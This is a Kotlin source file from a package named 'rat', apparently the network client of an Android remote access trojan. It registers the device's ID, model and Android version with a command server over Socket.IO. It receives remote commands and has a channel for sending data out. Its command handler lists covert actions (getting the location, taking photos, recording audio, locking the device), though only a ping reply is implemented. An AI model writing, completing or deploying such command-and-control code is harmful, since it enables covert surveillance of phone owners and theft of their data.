package com.rudrax.rat.network

import io.socket.client.IO
import io.socket.client.Socket
import org.json.JSONObject
import java.net.URISyntaxException

class SocketClient(private val serverUrl: String, private val deviceId: String) {
    
    private var socket: Socket? = null
    
    fun connect() {
        try {
            val wsUrl = serverUrl.replace("https://", "wss://").replace("http://", "ws://")
            val opts = IO.socket(wsUrl)
            
            opts.on(Socket.EVENT_CONNECT) {
                // Register device
                val data = JSONObject().apply {
                    put("device_id", deviceId)
                    put("name", android.os.Build.MODEL)
                    put("model", android.os.Build.MODEL)
                    put("android_version", android.os.Build.VERSION.RELEASE)
                }
                socket?.emit("device_register", data)
            }
            
            opts.on("remote_command") { args ->
                // Handle remote command
                if (args.isNotEmpty() && args[0] is JSONObject) {
                    val cmd = args[0] as JSONObject
                    handleCommand(cmd)
                }
            }
            
            socket = opts
            socket?.connect()
            
        } catch (e: URISyntaxException) {
            e.printStackTrace()
        }
    }
    
    fun disconnect() {
        socket?.disconnect()
        socket?.off()
    }
    
    fun sendSync(type: String, payload: Any) {
        val data = JSONObject().apply {
            put("device_id", deviceId)
            put("type", type)
            put("payload", payload)
        }
        socket?.emit("sync_data", data)
    }
    
    private fun handleCommand(cmd: JSONObject) {
        val action = cmd.optString("cmd")
        val args = cmd.optJSONObject("args")
        
        when (action) {
            "ping" -> socket?.emit("pong", JSONObject())
            "get_location" -> {
                // Trigger location update
            }
            "take_photo" -> {
                // Trigger camera
            }
            "start_recording" -> {
                // Start audio recording
            }
            "stop_recording" -> {
                // Stop audio recording
            }
            "lock_device" -> {
                // Device admin lock
            }
            // Add more commands as needed
        }
    }
}